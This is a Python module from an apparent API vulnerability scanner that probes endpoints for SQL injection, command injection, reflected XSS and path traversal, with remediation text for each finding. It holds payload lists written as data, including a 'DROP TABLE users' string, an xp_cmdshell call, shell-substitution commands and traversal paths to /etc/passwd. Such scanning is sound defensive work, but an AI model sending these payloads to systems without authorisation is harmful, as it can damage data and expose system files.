"""
Injection vulnerability detection module
Detects SQL Injection, Command Injection, XSS, and other injection flaws
"""
from typing import Dict, List, Any
import logging
from .http_client import send_request

logger = logging.getLogger(__name__)

# SQL Injection payloads
SQL_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1--",
    "'; DROP TABLE users--",
    "1' UNION SELECT NULL--",
    "admin'--",
    "' WAITFOR DELAY '0:0:5'--",
    "1' AND SLEEP(5)--",
    "'; EXEC xp_cmdshell('whoami')--",
]

# Command Injection payloads
COMMAND_PAYLOADS = [
    "; whoami",
    "| whoami",
    "& whoami",
    "`whoami`",
    "$(whoami)",
    "; ping -c 5 127.0.0.1",
    "| ping -n 5 127.0.0.1",
]

# XSS payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "<iframe src='javascript:alert(1)'>",
]

# Error indicators for SQL Injection
SQL_ERRORS = [
    "sql syntax",
    "mysql_fetch",
    "ora-",
    "postgresql",
    "sqlite_",
    "microsoft sql",
    "jdbc",
    "sqlexception",
    "odbc",
    "warning: pg_",
]

# Command injection indicators
COMMAND_INDICATORS = [
    "root:",
    "bin/bash",
    "cmd.exe",
    "system32",
    "reply from",
    "pinging",
]


def test_sql_injection(endpoint: str, token: str, method: str = "GET", 
                       params: Dict = None, body: Dict = None) -> List[Dict[str, Any]]:
    """
    Test for SQL Injection vulnerabilities
    """
    findings = []
    headers = {"Authorization": f"Bearer {token}"}
    
    logger.info(f"Testing SQL Injection on {endpoint}")
    
    # Test query parameters
    if params:
        for param_name in params.keys():
            for payload in SQL_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        params=test_params
                    )
                    
                    # Check for SQL errors in response
                    response_text = resp.text.lower()
                    for error in SQL_ERRORS:
                        if error in response_text:
                            findings.append({
                                'vulnerability': 'SQL Injection (Error-based)',
                                'type': 'SQL Injection',
                                'severity': 'CRITICAL',
                                'endpoint': endpoint,
                                'parameter': param_name,
                                'payload': payload,
                                'method': method,
                                'role': 'Any authenticated user',
                                'expected': 'Input should be sanitized, SQL errors should not be exposed',
                                'actual': f'SQL error exposed with payload: {payload}',
                                'evidence': f"SQL error detected in response: '{error}'. Payload: {payload}",
                                'description': f"Critical SQL Injection vulnerability in parameter '{param_name}'. "
                                             f"Malicious payload '{payload}' triggered database error: '{error}'. "
                                             f"Attacker can extract/modify data or compromise entire database.",
                                'remediation': 'URGENT: Use parameterized queries/prepared statements (e.g., JDBC PreparedStatement). '
                                             'Never concatenate user input into SQL queries. Implement input validation.'
                            })
                            logger.warning(f"🚨 SQL Injection found in {param_name}: {error}")
                            break
                    
                    # Check for unusual response times (time-based SQL injection)
                    if resp.elapsed.total_seconds() > 4 and 'SLEEP' in payload.upper():
                        findings.append({
                            'type': 'SQL Injection (Time-based)',
                            'severity': 'CRITICAL',
                            'endpoint': endpoint,
                            'parameter': param_name,
                            'payload': payload,
                            'method': method,
                            'evidence': f"Response delayed by {resp.elapsed.total_seconds():.2f} seconds",
                            'description': f"Time-based SQL Injection vulnerability in parameter '{param_name}'. "
                                         f"Server delayed response indicates successful injection.",
                            'remediation': 'Use parameterized queries or prepared statements.'
                        })
                        logger.warning(f"🚨 Time-based SQL Injection found in {param_name}")
                        
                except Exception as e:
                    logger.debug(f"Error testing SQL injection on {param_name}: {e}")
    
    # Test body parameters (for POST/PUT/PATCH)
    if body and method in ['POST', 'PUT', 'PATCH']:
        for field_name in body.keys():
            for payload in SQL_PAYLOADS[:3]:  # Test fewer payloads for body
                test_body = body.copy()
                test_body[field_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        json=test_body
                    )
                    
                    response_text = resp.text.lower()
                    for error in SQL_ERRORS:
                        if error in response_text:
                            findings.append({
                                'type': 'SQL Injection',
                                'severity': 'CRITICAL',
                                'endpoint': endpoint,
                                'parameter': field_name,
                                'payload': payload,
                                'method': method,
                                'evidence': f"SQL error detected: {error}",
                                'description': f"SQL Injection vulnerability in body field '{field_name}'.",
                                'remediation': 'Use parameterized queries or prepared statements.'
                            })
                            logger.warning(f"🚨 SQL Injection found in body field {field_name}")
                            break
                except Exception as e:
                    logger.debug(f"Error testing SQL injection on {field_name}: {e}")
    
    return findings


def test_command_injection(endpoint: str, token: str, method: str = "GET",
                          params: Dict = None, body: Dict = None) -> List[Dict[str, Any]]:
    """
    Test for Command Injection vulnerabilities
    """
    findings = []
    headers = {"Authorization": f"Bearer {token}"}
    
    logger.info(f"Testing Command Injection on {endpoint}")
    
    # Test query parameters
    if params:
        for param_name in params.keys():
            for payload in COMMAND_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        params=test_params
                    )
                    
                    response_text = resp.text.lower()
                    for indicator in COMMAND_INDICATORS:
                        if indicator in response_text:
                            findings.append({
                                'type': 'Command Injection',
                                'severity': 'CRITICAL',
                                'endpoint': endpoint,
                                'parameter': param_name,
                                'payload': payload,
                                'method': method,
                                'evidence': f"Command output detected: {indicator}",
                                'description': f"Command Injection vulnerability in parameter '{param_name}'. "
                                             f"Payload '{payload}' executed system command.",
                                'remediation': 'Never pass user input to system commands. '
                                             'Use allowlists and input validation.'
                            })
                            logger.warning(f"🚨 Command Injection found in {param_name}")
                            break
                            
                except Exception as e:
                    logger.debug(f"Error testing command injection on {param_name}: {e}")
    
    # Test body parameters
    if body and method in ['POST', 'PUT', 'PATCH']:
        for field_name in body.keys():
            for payload in COMMAND_PAYLOADS[:3]:
                test_body = body.copy()
                test_body[field_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        json=test_body
                    )
                    
                    response_text = resp.text.lower()
                    for indicator in COMMAND_INDICATORS:
                        if indicator in response_text:
                            findings.append({
                                'type': 'Command Injection',
                                'severity': 'CRITICAL',
                                'endpoint': endpoint,
                                'parameter': field_name,
                                'payload': payload,
                                'method': method,
                                'evidence': f"Command output detected: {indicator}",
                                'description': f"Command Injection vulnerability in body field '{field_name}'.",
                                'remediation': 'Never pass user input to system commands.'
                            })
                            logger.warning(f"🚨 Command Injection found in body field {field_name}")
                            break
                except Exception as e:
                    logger.debug(f"Error testing command injection on {field_name}: {e}")
    
    return findings


def test_xss(endpoint: str, token: str, method: str = "GET",
            params: Dict = None, body: Dict = None) -> List[Dict[str, Any]]:
    """
    Test for Cross-Site Scripting (XSS) vulnerabilities
    """
    findings = []
    headers = {"Authorization": f"Bearer {token}"}
    
    logger.info(f"Testing XSS on {endpoint}")
    
    # Test query parameters
    if params:
        for param_name in params.keys():
            for payload in XSS_PAYLOADS:
                test_params = params.copy()
                test_params[param_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        params=test_params
                    )
                    
                    # Check if payload is reflected without encoding
                    if payload in resp.text:
                        findings.append({
                            'vulnerability': 'Cross-Site Scripting (XSS) - Reflected',
                            'type': 'Cross-Site Scripting (XSS)',
                            'severity': 'HIGH',
                            'endpoint': endpoint,
                            'parameter': param_name,
                            'payload': payload,
                            'method': method,
                            'role': 'Any authenticated user',
                            'expected': 'User input should be HTML-encoded in output',
                            'actual': f'Malicious script reflected unescaped: {payload[:50]}',
                            'evidence': f"XSS payload reflected without encoding: {payload}",
                            'description': f"High-severity Reflected XSS vulnerability in parameter '{param_name}'. "
                                         f"Malicious script '{payload}' is reflected in response without HTML encoding. "
                                         f"Attacker can steal cookies, session tokens, or perform actions as victim.",
                            'remediation': 'Encode all user input before displaying (HTML encode < > " \' &). '
                                         'Use Content-Security-Policy header. Consider using framework auto-escaping (e.g., Thymeleaf, JSP with JSTL).'
                        })
                        logger.warning(f"🚨 XSS found in {param_name}")
                        break
                        
                except Exception as e:
                    logger.debug(f"Error testing XSS on {param_name}: {e}")
    
    # Test body parameters
    if body and method in ['POST', 'PUT', 'PATCH']:
        for field_name in body.keys():
            for payload in XSS_PAYLOADS[:2]:  # Test fewer payloads
                test_body = body.copy()
                test_body[field_name] = payload
                
                try:
                    resp = send_request(
                        method,
                        endpoint,
                        headers=headers,
                        json=test_body
                    )
                    
                    if payload in resp.text:
                        findings.append({
                            'type': 'Cross-Site Scripting (XSS)',
                            'severity': 'HIGH',
                            'endpoint': endpoint,
                            'parameter': field_name,
                            'payload': payload,
                            'method': method,
                            'evidence': f"Payload reflected unescaped in response",
                            'description': f"XSS vulnerability in body field '{field_name}'.",
                            'remediation': 'Encode all user input before displaying.'
                        })
                        logger.warning(f"🚨 XSS found in body field {field_name}")
                        break
                except Exception as e:
                    logger.debug(f"Error testing XSS on {field_name}: {e}")
    
    return findings


def test_path_traversal(endpoint: str, token: str) -> List[Dict[str, Any]]:
    """
    Test for Path Traversal vulnerabilities
    """
    findings = []
    headers = {"Authorization": f"Bearer {token}"}
    
    logger.info(f"Testing Path Traversal on {endpoint}")
    
    traversal_payloads = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    ]
    
    for payload in traversal_payloads:
        # Test as query parameter
        try:
            resp = send_request(
                "GET",
                endpoint,
                headers=headers,
                params={"file": payload}
            )
            
            # Check for file content indicators
            if "root:" in resp.text or "[boot loader]" in resp.text:
                findings.append({
                    'type': 'Path Traversal',
                    'severity': 'HIGH',
                    'endpoint': endpoint,
                    'payload': payload,
                    'method': 'GET',
                    'evidence': f"System file content detected in response",
                    'description': f"Path Traversal vulnerability allows reading system files. "
                                 f"Payload '{payload}' accessed sensitive files.",
                    'remediation': 'Validate and sanitize file paths. Use allowlists. '
                                 'Avoid direct file path from user input.'
                })
                logger.warning(f"🚨 Path Traversal found: {payload}")
                break
        except Exception as e:
            logger.debug(f"Error testing path traversal: {e}")
    
    return findings


def comprehensive_injection_tests(endpoints: List[str], token: str, 
                                  openapi_spec: Dict = None) -> List[Dict[str, Any]]:
    """
    Run comprehensive injection tests on all endpoints
    """
    all_findings = []
    
    logger.info(f"Starting comprehensive injection tests on {len(endpoints)} endpoints")
    
    for endpoint in endpoints:
        # Skip authentication endpoints to avoid lockouts
        if any(x in endpoint.lower() for x in ['/login', '/register', '/auth', '/token']):
            logger.debug(f"Skipping auth endpoint: {endpoint}")
            continue
        
        # Determine HTTP method and parameters from OpenAPI spec
        method = "GET"
        params = {"id": "1"}  # Default test parameter
        body = None
        
        if openapi_spec:
            # Parse OpenAPI spec to get method and parameters
            # This is simplified - full implementation would parse the spec properly
            pass
        
        # Test SQL Injection
        sql_findings = test_sql_injection(endpoint, token, method, params, body)
        all_findings.extend(sql_findings)
        
        # Test Command Injection
        cmd_findings = test_command_injection(endpoint, token, method, params, body)
        all_findings.extend(cmd_findings)
        
        # Test XSS
        xss_findings = test_xss(endpoint, token, method, params, body)
        all_findings.extend(xss_findings)
        
        # Test Path Traversal
        traversal_findings = test_path_traversal(endpoint, token)
        all_findings.extend(traversal_findings)
    
    logger.info(f"Injection tests completed. Found {len(all_findings)} vulnerabilities")
    return all_findings
